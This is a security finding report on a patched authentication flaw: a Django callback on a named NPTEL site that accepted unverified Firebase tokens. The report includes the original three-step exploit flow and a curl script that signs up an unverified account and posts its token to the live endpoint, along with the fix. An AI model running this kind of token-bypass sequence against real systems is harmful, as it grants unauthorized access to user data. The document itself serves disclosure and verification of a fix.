# F2 - Backend Accepts Unverified Tokens

**Severity:** HIGH
**Status (Dec 2026):** PATCHED
**The single biggest fix**

## What it was

The `/auth/callback/` Django endpoint accepted Firebase ID tokens **without checking**
`email_verified`. Anyone who created a Firebase account (F1) could get a session
as if they were a legitimate candidate.

## The fix (deployed ~Nov 2026)

```
POST /auth/callback/ with email_verified:false token
→ 403 {"success": false, "error": "email_not_verified"}
```

The backend now checks `user.email_verified` before granting a session.

## Original exploit flow

1. `accounts:signUp` → token with `email_verified: false`
2. POST `/auth/callback/` → 200, session cookie
3. All candidate data accessible

## How to verify the fix

```bash
# Create an unverified account
TOKEN=$(curl -s "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIza<redacted>" \
  -H "Content-Type: application/json" \
  -d '{"email":"test@example.com","password":"TestPass123!","returnSecureToken":true}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin)['idToken'])")

# Get CSRF token from login page
curl -s -c /tmp/cookies.txt 'https://beta.nptel.ac.in/auth/login/' -o /dev/null
CSRFTOKEN=$(grep csrftoken /tmp/cookies.txt | awk '{print $NF}')

# Try callback
curl -s -b /tmp/cookies.txt -c /tmp/cookies.txt \
  -X POST "https://beta.nptel.ac.in/auth/callback/" \
  -H "Content-Type: application/json" \
  -H "X-CSRFToken: $CSRFTOKEN" \
  -H "Referer: https://beta.nptel.ac.in/auth/login/?next=/" \
  -d "{\"idToken\":\"$TOKEN\",\"next\":\"/\"}"
```

Response: `{"success": false, "error": "email_not_verified"}`

## Fix recommendation (original, implemented)

Add a single check in the callback handler:
```python
if not user.email_verified:
    return JsonResponse({"success": False, "error": "email_not_verified"}, status=403)
```

## Related

- **F2b** (CRITICAL) - Account takeover, cascading fix
- **S1-S7** - SWAYAM SSO also checked (was already correct, served as reference)
